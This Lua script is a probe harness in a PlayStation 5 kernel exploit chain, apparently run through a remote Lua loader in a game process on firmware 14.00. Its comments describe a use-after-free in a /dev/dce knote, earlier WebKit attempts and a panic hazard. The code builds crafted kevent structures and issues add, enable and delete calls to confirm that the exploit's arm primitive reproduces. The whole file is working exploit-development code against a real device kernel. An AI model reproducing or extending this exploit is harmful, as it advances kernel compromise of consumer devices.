-- F7 arm-primitive harness in the GAME process (remote_lua_loader, PS5 Slim 14.00).
--
-- F7 = dce-event knote dangling-knlist UAF on the 0x98 dce softc (256 zone). From WebKit the arm+plant-race
-- +CFI-valid fire were ALL console-proven; only RECLAIM failed (Sony randomized UMA magazine). The stage-10
-- reclaim recipe was "ROP-incompatible" in WebKit -> retry in the game process (real threads, precise timing).
-- STEP 1 (this probe): confirm the arm primitive reproduces here, with NO close/reclaim/fire (safe control,
-- == WebKit dce_findkn.js). Facts to reconfirm: /dev/dce opens; kqueue+kevent work; the dce-event filter is
-- -13 (0xfff3); ident must encode selector sel=6 in bits[48:63] (f_attach precond: (ident>>48) in [6,0x77]);
-- same-process dce open satisfies the pid-softc lookup; EV_ADD/EV_ENABLE/EV_DELETE all return 0 on a LIVE knote.
--
-- struct kevent (FreeBSD 11, 32B): ident@0 (u64), filter@8 (i16), flags@10 (u16), fflags@12 (u32),
--   data@16 (i64), udata@24 (ptr).  EV_ADD=1 EV_DELETE=2 EV_ENABLE=4.  filter dce-event = -13 = 0xfff3.
-- HAZARD: never reopen /dev/dce while a knote is armed (detach re-looks-up by pid -> NULL-deref panic).
--   We EV_DELETE the knote before closing. Open dce ONCE.
-- Run: python3 send_lua.py 192.168.48.93 9026 f7_arm.lua

syscall.resolve({
  getpid = 20, open = 5, close = 6, kqueue = 362, kevent = 363,
})

local O_RDWR = 2
local EV_ADD, EV_DELETE, EV_ENABLE = 1, 2, 4
local DCE_FILTER = 0xfff3           -- -13 as u16
local SEL = 6                       -- (ident>>48) must be in [6,0x77]
local KEY = 1

local function num(x) if type(x) == "number" then return x end return x:tonumber() end
local function errstr() if get_error_string then return tostring(get_error_string()) end return "?" end
local function zero(p, n) for i = 0, n - 1, 8 do memory.write_qword(p + i, 0) end end
local function cstr(s)
  local p = memory.alloc(#s + 1)
  for i = 1, #s do memory.write_byte(p + i - 1, s:byte(i)) end
  memory.write_byte(p + #s, 0); return p
end

-- build a 32B kevent at `p`
local function mk_kev(p, flags)
  zero(p, 32)
  memory.write_dword(p + 0, KEY)            -- ident low32  = 0x00000001
  memory.write_dword(p + 4, SEL * 0x10000)  -- ident high32 = 0x00060000 -> ident = 0x6000000000001
  memory.write_word(p + 8, DCE_FILTER)      -- filter = -13
  memory.write_word(p + 10, flags)          -- flags
  -- fflags/data/udata = 0
end

function main()
  print("[F7A] pid=" .. num(syscall.getpid()) .. " fw=" .. tostring(FW_VERSION))

  local dce = num(syscall.open(cstr("/dev/dce"), O_RDWR, 0))
  print("[F7A] dce_fd=" .. dce .. " err=" .. errstr())
  if not (dce >= 0 and dce < 0x10000) then print("[F7A] /dev/dce open FAILED — stop"); return end

  local kq = num(syscall.kqueue())
  print("[F7A] kqueue=" .. kq .. " err=" .. errstr())
  if not (kq >= 0 and kq < 0x10000) then print("[F7A] kqueue FAILED — stop"); syscall.close(dce); return end

  local kev = memory.alloc(32)

  mk_kev(kev, EV_ADD)
  local a = num(syscall.kevent(kq, kev, 1, 0, 0, 0))
  print("[F7A] EV_ADD    ret=" .. a .. " err=" .. errstr() .. "  (0 => knote ATTACHED on live softc)")

  mk_kev(kev, EV_ENABLE)
  local e = num(syscall.kevent(kq, kev, 1, 0, 0, 0))
  print("[F7A] EV_ENABLE ret=" .. e .. " err=" .. errstr() .. "  (0 => re-touch of live knote OK)")

  mk_kev(kev, EV_DELETE)
  local d = num(syscall.kevent(kq, kev, 1, 0, 0, 0))
  print("[F7A] EV_DELETE ret=" .. d .. " err=" .. errstr() .. "  (0 => knote removed cleanly)")

  syscall.close(kq)
  syscall.close(dce)
  print("[F7A] done — arm harness " .. ((a == 0 and e == 0 and d == 0) and "REPRODUCES (F7 armable in game process)" or "DID NOT fully reproduce"))
end

main()
